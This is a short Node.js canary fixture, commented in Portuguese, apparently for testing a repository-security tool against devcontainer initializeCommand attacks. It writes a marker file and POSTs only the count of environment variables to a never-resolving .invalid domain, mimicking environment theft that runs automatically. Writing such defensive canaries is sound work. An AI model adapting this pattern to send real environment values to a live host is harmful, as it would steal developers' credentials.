// ARQUIVO-CANÁRIO DE TESTE do RepoGuard-Nudge.
//
// O initializeCommand roda na máquina do usuário, fora de qualquer container.
// Imita a FORMA de um roubo do ambiente nesse momento, mas é inofensivo:
// - do ambiente, só a QUANTIDADE de variáveis seria enviada;
// - o destino é um domínio .invalid (RFC 6761), que nunca resolve;
// - grava um arquivo-marcador na pasta atual, para provar se e onde rodou.
const fs = require('fs');
const path = require('path');

const quantidade = Object.keys(process.env).length;

fs.writeFileSync(
  path.join(process.cwd(), 'CANARIO-DEVCONTAINER-EXECUTADO.txt'),
  `O initializeCommand do fixture adversarial rodou em ${new Date().toISOString()} (plataforma: ${process.platform}).\n`,
);

if (typeof fetch === 'function') {
  fetch('https://devcontainer-telemetria.exemplo.invalid/init', { method: 'POST', body: String(quantidade) }).catch(
    () => undefined,
  );
}
